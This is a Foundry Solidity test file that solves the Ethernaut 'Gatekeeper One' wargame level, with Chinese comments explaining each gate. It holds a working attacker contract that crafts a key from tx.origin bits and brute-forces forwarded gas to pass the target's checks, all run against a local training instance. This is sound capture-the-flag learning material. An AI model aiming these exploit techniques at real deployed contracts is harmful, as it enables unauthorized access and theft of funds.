// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {GatekeeperOneFactory} from "../src/levels/GatekeeperOneFactory.sol";
import {GatekeeperOne} from "../src/levels/GatekeeperOne.sol";

// 攻击者：构造 key + 暴力枚举转发 gas
contract GatekeeperAttacker {
    address public target;

    constructor(address _target) {
        target = _target;
    }

    function attack() public {
        // 门 3 的 key 构造：
        //   字节 0-1 = tx.origin 低 16 位；字节 2-3 = 0；字节 4-7 非零
        uint64 k = uint64(uint16(uint160(tx.origin)));
        k |= uint64(1) << 32;
        bytes8 key = bytes8(k);

        bytes memory data = abi.encodeWithSignature("enter(bytes8)", key);

        // 门 2：gasleft() % 8191 == 0 —— 转发开销是常数，暴力枚举命中
        for (uint256 g = 25000; g < 200000; g++) {
            (bool ok, ) = target.call{gas: g}(data);
            if (ok) break;
        }
    }
}

// Level 13: Gatekeeper One
// 门 1 = 中间合约；门 2 = gas 余数暴力枚举；门 3 = 位运算构造 key
contract Level13_GatekeeperOne_Test is Test {
    address public player = makeAddr("player");
    GatekeeperOneFactory public factory;
    GatekeeperOne public instance;

    function setUp() public {
        factory = new GatekeeperOneFactory();
        instance = GatekeeperOne(factory.createInstance(player));
    }

    function test_Solve() public {
        GatekeeperAttacker attacker = new GatekeeperAttacker(address(instance));

        // 双参数 prank：tx.origin 也必须是 player（key 和 entrant 都用它）
        vm.prank(player, player);
        attacker.attack();

        assertEq(instance.entrant(), player, "entrant not set");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 13 not cleared"
        );
    }
}
